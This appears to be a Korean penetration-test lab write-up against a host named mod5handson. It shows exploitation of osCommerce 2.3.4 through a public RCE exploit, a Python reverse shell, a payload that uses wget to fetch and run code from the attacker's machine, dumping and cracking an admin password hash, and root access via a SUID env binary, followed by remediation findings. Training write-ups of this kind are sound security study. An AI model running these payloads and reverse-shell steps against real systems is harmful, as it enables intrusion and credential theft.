# mod5handson 노트

## 개요

## 모의해킹 수행 내용
- 기간: 04/20/2026
- 호스트 이름: mod5handson
- IP 주소: 172.31.141.208
- 목적: 보안 취약점 진단 및 침투테스트

1. 정보 수집
2. 웹서버 디렉토리 브루트포스 중 osCommerce v2.3.4 발견
3. 공개 익스플로잇으로 osCommerce 침투 성공 -> 도커
4. 도커 안 로컬호스트에서만 실행중이였던 mysql 백엔드 디비 확인
5. MySQL 백엔드 안 osCommerve 디비 속 webadmin 유저의 MD5 해시화된 비밀번호 확인
6. MD5 해시 크래킹 -> webadmin 유저의 평문 비밀번호 획득
7. webadmin 유저로 SSH 접속
8. 권한 상승 정보수집 중 SUID 비트설정된 `/usr/bin/env` 바이너리 확인. GTFOBINs를 이용해 루트 유저 권한 획득


### 정보 수집

Nmap - top1000 + Detailed
```
└─$ nmap -p 22,8080 -sV -sC -Pn -n --open --min-rate 2000 172.31.141.208 -oA tcpDet
ailed
Starting Nmap 7.95 ( https://nmap.org ) at 2026-04-20 13:44 KST
Nmap scan report for 172.31.141.208
Host is up (0.010s latency).

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.1 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 a0:9d:bd:52:eb:ec:3f:02:5b:83:7f:84:6f:45:12:b8 (ECDSA)
|_  256 e5:c4:d9:68:43:48:9d:71:b0:91:07:04:b5:c7:8c:43 (ED25519)
8080/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-open-proxy: Proxy might be redirecting requests
|_http-title: Under Construction...
|_http-server-header: Apache/2.4.18 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 6.99 seconds

```
-OpenSSH 8.9p1 - 바로 공격할만한 취약점이 존재하지 않음. 일단 웹 서버 위주로 모의해킹 진행.

### 웹 (8080)
- Ubuntu + Apache/2.4.18
- 온라인 도박 관련 웹사이트?
    - 블로그/트위터 로고는 쓸모없는 곳으로 링크 됨

- Robots.txt. - X
- Gobuster -> 눈여겨볼만한 디렉토리 발견
    - /docs
    - /catalog
- osCommerce online merchant v2.3.4 발견


gobuster
```
/.hta                 (Status: 403) [Size: 295]
/catalog              (Status: 301) [Size: 325] [--> http://172.31.141.208:8080/catalog/]
/cgi-bin/             (Status: 403) [Size: 299]
/.htpasswd            (Status: 403) [Size: 300]
/.htaccess            (Status: 403) [Size: 300]
/css                  (Status: 301) [Size: 321] [--> http://172.31.141.208:8080/css/]
/docs                 (Status: 301) [Size: 322] [--> http://172.31.141.208:8080/docs/]
/favicon.ico          (Status: 200) [Size: 5558]
/index.php            (Status: 200) [Size: 1076]
/phpmyadmin           (Status: 301) [Size: 328] [--> http://172.31.141.208:8080/phpmyadmin/]
/server-status        (Status: 403) [Size: 304]
```

### PHPMyAdmin
- 기본 mysql + phpmyadmin 설치시 empty 비밀번호 설정은 아님. 계정 필요. 프루트포스?

![alt text](image.png)

#### osCommerce
- osCommerce 2.3.4
- 2014년 7월 출시 - 취약점 존재 가능성 매우 높음.
- https://www.exploit-db.com/exploits/44374
    - RCE
    - /install 디렉토리가 존재할 시 사용자 인증 없이 `install_4.php` 파일을 풀러와 설정 파일 생성 가능. 설정 파일 안에 PHP 코드 인젝션을 통해 RCE 가능. 이후 설정 파일 ("config file") 을 브라우저로 방문 해 삽입된 PHP 코드 실행.


### 취약점 공격 및 도커 초기 침투

- 개념증명용으로 `echo hello world` 페이로드를 실행.
```
import requests

# enter the the target url here, as well as the url to the install.php (Do NOT remove the ?step=4)
base_url = "http://172.31.141.208:8080/catalog/"
target_url = "http://172.31.141.208:8080/catalog/install/install.php?step=4"

payload = '\');'
payload += 'system("echo hello world");'    # this is where you enter you PHP payload
payload += '/*'
```

- 페이로드가 `DB_DATABASE` 라는 POST 파라미터 안으로 들어가고, 이게 `configure.php` 파일의 `'  define(\'DB_DATABASE\', \'' . trim($HTTP_POST_VARS['DB_DATABASE']) . '\');' . "\n"` define문 안의 trim(...) 함수에서 실행됨.

```
└─$ python3 44374.py
[+] Successfully launched the exploit. Open the following URL to execute your code

http://172.31.141.208:8080/catalog/install/includes/configure.php
```

성공!
![alt text](image-3.png)

---

- 개념 증명 성공했으니 리버스쉘 생성.

리버스쉘 페이로드
```
import socket,subprocess,os

s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("10.8.2.44",443))
os.dup2(s.fileno(),0)
os.dup2(s.fileno(),1)
os.dup2(s.fileno(),2)

import pty
pty.spawn("sh")
```

- 익스플로잇 업데이트
    - 공격자 칼리 머신에서 rev.py 다운로드 후 `python3 rev.py`로 리버스쉘 실행
```
[ . . . ]
payload = '\');'                          
payload += 'system("wget http://10.8.2.44:8443/rev.py; python3 rev.py");'    # this is where you enter you PHP payload
payload += '/*'
[ . . . ]
```

- 익스플로잇 성공, `www-data` 유저로 리버스 쉘 받음.
```
└─$python3 -m http.server 8443
Serving HTTP on 0.0.0.0 port 8443 (http://0.0.0.0:8443/) ...
172.31.233.19 - - [09/Dec/2023 18:45:45] "GET /rev.py HTTP/1.1" 200 -

$ nc -lvnp 443
listening on [any] 443 ...
connect to [10.8.0.2] from (UNKNOWN) [172.31.233.19] 50076
$ id
id
uid=1000(www-data) gid=50(staff) groups=50(staff)
```


-osCommerce 웹서버를 운영중이던 도커안으로 침투

```
www-data@b45d3ed5b7bb:/$ ls -alh /.dockerenv
-rwxr-xr-x 1 root root 0 Sep 24  2023 /.dockerenv
```

- Full TTY 업그레이드

- 도커 탈출을 하던지, 정보를 수집해서 호스트로 pivot 고려

- Linpeas 다운로드 후 권한 상승 정보 수집
    - 하려고 했는데 Linpeas가 자꾸 멈춰서 LinEnum.sh 사용

- 로컬호스트에서만 접근 가능한 mysql 존재 - root:빈 비밀번호로 접근 가능!
```
-e \e[00;31m[-] Listening TCP:\e[00m
State      Recv-Q Send-Q Local Address:Port               Peer Address:Port

LISTEN     0      80     127.0.0.1:3306                     *:*
LISTEN     0      511          *:80                       *:*

[+] We can connect to the local MYSQL service as 'root' and without a password!
mysqladmin  Ver 8.42 Distrib 5.7.23, for Linux on x86_64c09   0:00 apache2 -D
FORECROUND
Copyright (c) 2000, 2018, Oracle and/or its affiliates. All rights reserved.
```

- MySQL
```
mysql> show databases;
+--------------------+
| Database           |
+--------------------+
| information_schema |
| mysql              |
| oscommerceAiejvNeposI |
| performance_schema |
| sys                |
+--------------------+
5 rows in set (0.01 sec)

mysql> use oscommerceAiejvNeposI;

mysql> select * from administrators;
+----+-----------+---------------------------------------+
| id | user_name | user_password                         |
+----+-----------+---------------------------------------+
|  1 | webadmin  | $P$BJad.2XIwol.C2yk/jXkPuIJU7DXla.    |
+----+-----------+---------------------------------------+
```

- webadmin 유저의 MD5 Wordpress 해시 크래킹
```
$ john --wordlist=/usr/share/wordlists/rockyou.txt webadmin.md5
[ . . . ]
Press 'q' or Ctrl-C to abort, almost any other key for status
trust1           (?)
1g 0:00:00:00 DONE (2023-12-09 19:07) 1.923g/s 30276p/s 30276c/s 30276C/s elizabeth3..TWEETY1
Use the "--show --format=phpass" options to display all of the cracked passwords reliably
Session completed.
```

- webadmin:trust1으로 호스트 SSH 침투 - 성공
```
webadmin@ip-172-31-233-19:~$ id;hostname;ip a

uid=1001(webadmin) gid=1001(webadmin) groups=1001(webadmin)

ip-172-31-233-19

[ . . . ]
2: ens5: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 9001 qdisc mq state UP group default qlen 1000
    link/ether 06:40:28:b0:d5:52 brd ff:ff:ff:ff:ff:ff
    altname enp0s5
    inet 172.31.233.19/17 metric 100 brd 172.31.255.255 scope global dynamic ens5
```


### 권한 상승

- 똑같이 linpeas/linenum 사용해서 webadmin -> root 유저로 권한 상승 시도
    - linpeas - 오렌지 -> 빨강 -> 초록 순서대로 확인

- 오렌지 발견 - SUID - /usr/bin/env 
```
webadmin@ip-172-31-233-19:/dev/shm$ ls -alh /usr/bin/env
-rwsr-sr-x 1 root root 43K Feb  7  2022 /usr/bin/env

webadmin@ip-172-31-233-19:~$ env /bin/sh -p
# id
uid=1001(webadmin) gid=1001(webadmin) euid=0(root) egid=0(root) groups=0(root),1001(webadmin)

```

- 루트 권한 획득
```
id ; hostname ; ip a
uid=1001(webadmin) gid=1001(webadmin) euid=0(root) egid=0(root) groups=0(root),1001(webadmin)
ip-172-31-233-19
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
        valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host
        valid_lft forever preferred_lft forever
2: ens5: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 9001 qdisc mq state UP group default qlen 1000
    link/ether 06:40:28:b0:d5:52 brd ff:ff:ff:ff:ff:ff
    altname enp0s5
    inet 172.31.233.19/17 metric 100 brd 172.31.255.255 scope global dynamic ens5
```

### 취약점 및 대응 방안

1. 오래된 PHP버전 사용중

![alt text](image-1.png)

2. 방치된 osCommerce 설치 페이지

- 프로덕션 환경에서 eCommerce 어플리케이션의 설치 페이지가 인터넷에 노출되어 있으면 안됨.

![alt text](image-2.png)

3. 오래된 도커 운영체제 사용중
```
Linux b45d3ed5b7bb 5.19.0-1025-aws #26~22.04.1-Ubuntu SMP Mon Apr 24 01:58:15 UTC 2023 x86_64 x86_64 x86_64 GNU/Linux
www-data@b45d3ed5b7bb:/dev/shm$ cat /etc/os-release
NAME="Ubuntu"
VERSION="16.04.5 LTS (Xenial Xerus)"
ID=ubuntu
ID_LIKE=debian
PRETTY_NAME="Ubuntu 16.04.5 LTS"
VERSION_ID="16.04"
HOME_URL="http://www.ubuntu.com/"
SUPPORT_URL="http://help.ubuntu.com/"
BUG_REPORT_URL="http://bugs.launchpad.net/ubuntu/"
VERSION_CODENAME=xenial
UBUNTU_CODENAME=xenial
```
4. osCommerce v2.3.4 원격 코드 실행 취약점
```
└─$ python3 44374.py
[+] Successfully launched the exploit. Open the following URL to execute your code

http://172.31.141.208:8080/catalog/install/includes/configure.php


└─$python3 -m http.server 8443
Serving HTTP on 0.0.0.0 port 8443 (http://0.0.0.0:8443/) ...
172.31.233.19 - - [09/Dec/2023 18:45:45] "GET /rev.py HTTP/1.1" 200 -

$ nc -lvnp 443
listening on [any] 443 ...
connect to [10.8.0.2] from (UNKNOWN) [172.31.233.19] 50076
$ id
id
uid=1000(www-data) gid=50(staff) groups=50(staff)
```


5. 도커 안 MySQL 데이터베이스 루트 유저 비밀번호 미사용
```
www-data@b45d3ed5b7bb:/dev/shm$ mysql -u root
Welcome to the MySQL monitor.  Commands end with ; or \g.
Your MySQL connection id is 5
Server version: 5.7.23-0ubuntu0.16.04.1-log (Ubuntu)

Copyright (c) 2000, 2018, Oracle and/or its affiliates. All rights reserved.

Oracle is a registered trademark of Oracle Corporation and/or its
affiliates. Other names may be trademarks of their respective
owners.

Type 'help;' or '\h' for help. Type '\c' to clear the current input statement.

```

6. 도커 내 MySQL 관리자 유저 약한 비밀번호 설정
```
$ john --wordlist=/usr/share/wordlists/rockyou.txt webadmin.md5
[ . . . ]
Press 'q' or Ctrl-C to abort, almost any other key for status
trust1           (?)
1g 0:00:00:00 DONE (2023-12-09 19:07) 1.923g/s 30276p/s 30276c/s 30276C/s elizabeth3..TWEETY1
Use the "--show --format=phpass" options to display all of the cracked passwords reliably
Session completed.
```

7. 도커 내 MySQL 관리자 유저 약한 해시 알고리즘 사용
- End of Life 인 MD5 해시를 이용해 webadmin 유저의 비밀번호 해시.

```
mysql> use oscommerceAiejvNeposI;

mysql> select * from administrators;
+----+-----------+---------------------------------------+
| id | user_name | user_password                         |
+----+-----------+---------------------------------------+
|  1 | webadmin  | $P$BJad.2XIwol.C2yk/jXkPuIJU7DXla.    |
+----+-----------+---------------------------------------+
```
8. 호스트 잘못된 SUID 설정 - /usr/bin/env
```
webadmin@ip-172-31-233-19:/dev/shm$ ls -alh /usr/bin/env
-rwsr-sr-x 1 root root 43K Feb  7  2022 /usr/bin/env

webadmin@ip-172-31-233-19:~$ env /bin/sh -p
# id
uid=1001(webadmin) gid=1001(webadmin) euid=0(root) egid=0(root) groups=0(root),1001(webadmin)
```

## 아티팩트 (Artifact) 생성
- osCommerce 도커 - 삭제 확인
    - 04/20 4:00pm - /app/catalog/install/includes/rev.py
    - 04/20 4:04pm - /dev/shm/linpeas.sh
    - 04/20 4:14pm - /dev/shm/LinEnum.sh

- 호스트 - 삭제 확인
    - 04/20 4:24pm -/dev/shm/linpeas.sh, /dev/shm/linpeas.output
